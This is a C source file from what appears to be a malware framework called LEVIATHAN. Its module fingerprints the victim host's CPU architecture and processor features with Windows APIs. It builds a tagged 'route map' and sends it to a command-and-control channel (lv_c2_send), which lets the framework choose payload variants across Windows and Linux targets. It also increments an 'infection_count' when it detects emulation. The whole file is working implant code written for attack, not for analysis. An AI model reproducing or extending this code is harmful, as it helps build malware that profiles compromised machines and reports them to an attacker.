/*
 * LEVIATHAN — MULTI ARCH (Tier 5, Swarm)
 * Cross-arch payload arbiter. Detects the host CPU arch via
 * GetNativeSystemInfo + IsProcessorFeaturePresent and queries which
 * architectures the builder can produce variants for.
 *
 * Emits a route map. If we detect we're running under x86 emulation
 * on ARM (poor-man's check via PF_FASTFAIL_AVAILABLE), bump infection
 * count so devourer_run_all_vectors hears the mismatch.
 */

#include "../include/roles.h"

static const char *g_arch_tags[] = {
    "x86_64-pc-windows", "aarch64-pc-windows",
    "x86_64-unknown-linux", "aarch64-unknown-linux",
    "mips-unknown-linux", "armv7-unknown-linux"
};
#define N_ARCH (sizeof(g_arch_tags)/sizeof(g_arch_tags[0]))

static u32 detect_host_arch(void) {
    SYSTEM_INFO si;
    GetNativeSystemInfo(&si);
    switch (si.wProcessorArchitecture) {
        case PROCESSOR_ARCHITECTURE_AMD64: return 0;
        case PROCESSOR_ARCHITECTURE_ARM64: return 1;
        case PROCESSOR_ARCHITECTURE_ARM:   return 5;
        default:                            return 0;
    }
}

void lv_role_multi_arch(void) {
    u32 host_arch = detect_host_arch();

    int native = IsProcessorFeaturePresent(PF_FASTFAIL_AVAILABLE);

    u8 map[8 + N_ARCH];
    u32 p = 0;
    *(u32 *)(map + p) = 0x41524348;       /* "ARCH" */
    p += 4;
    map[p++] = (u8)host_arch;
    map[p++] = (u8)native;
    map[p++] = (u8)(IsProcessorFeaturePresent(PF_ARM_64_VAES_INSTRUCTIONS_AVAILABLE) ? 1 : 0);
    map[p++] = (u8)(IsProcessorFeaturePresent(PF_XSAVE_ENABLED) ? 1 : 0);
    for (u32 i = 0; i < N_ARCH; i++) {
        map[p++] = (i == host_arch) ? (u8)1 : (u8)0;
    }
    lv_c2_send(map, p);

    if (!native) {
        InterlockedIncrement((volatile LONG *)&g_state.infection_count);
    }
}
